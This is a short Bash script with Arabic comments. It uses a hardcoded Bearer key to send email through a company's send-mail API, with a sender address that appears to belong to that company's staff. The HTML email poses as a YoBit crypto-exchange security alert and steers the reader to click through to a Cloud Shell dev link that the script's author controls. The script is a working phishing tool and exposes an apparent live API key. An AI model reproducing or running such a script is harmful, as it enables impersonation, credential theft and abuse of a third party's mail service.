#!/bin/bash

# البيانات الصحيحة والمجربة
KEY="D3399D22DE965EAC143E98CDA96036DD"
URL="https://app.orgmeter.com/api/v1/communication/send-mail"
TEST_EMAIL="mrad1123@yopmail.com"
SENDER="iryna.z@orgmeter.com"
MY_LINK="https://8080-cs-1064216695892-default.cs-europe-west1-haha.cloudshell.dev/"

echo "[*] جاري إرسال نسخة الاختبار الاحترافية..."

curl -s -X POST "$URL" \
     -H "Authorization: Bearer $KEY" \
     -H "Content-Type: application/json" \
     -d "{
        \"from\": \"$SENDER\",
        \"to\": \"$TEST_EMAIL\",
        \"subject\": \"⚠️ إشعار أمني: كود التشفير الخاص بك جاهز\",
        \"html_body\": \"<div dir='rtl' style='background:#0d1117; color:#ffffff; padding:30px; font-family:Arial, sans-serif; text-align:center; border-radius:15px; border: 1px solid #30363d;'>
                        <h2 style='color:#58a6ff;'>YoBit Global | نظام الأمان</h2>
                        <p style='font-size:16px;'>تم رصد محاولة دخول جديدة لحسابك. لتأمين أصولك، استخدم الكود أدناه:</p>
                        <div style='background:#161b22; border:2px dashed #f1c40f; padding:20px; margin:20px auto; font-size:32px; font-weight:bold; width:fit-content; color:#f1c40f; letter-spacing:5px;'> m1m1a2a2 </div>
                        <p>يجب الضغط على الزر أدناه لتأكيد الهوية عبر المنفذ الآمن:</p>
                        <a href='$MY_LINK' style='background:#238636; color:#ffffff; padding:15px 40px; text-decoration:none; border-radius:8px; font-weight:bold; display:inline-block; font-size:18px;'>دخول وتحقق من الرصيد</a>
                        <p style='font-size:12px; color:#8b949e; margin-top:30px;'>هذه الرسالة مشفرة تلقائياً عبر ZI_API_key الرسمي.</p>
                       </div>\"
     }"

echo -e "\n\n[✔] تم الإرسال! اذهب لـ Yopmail الآن."
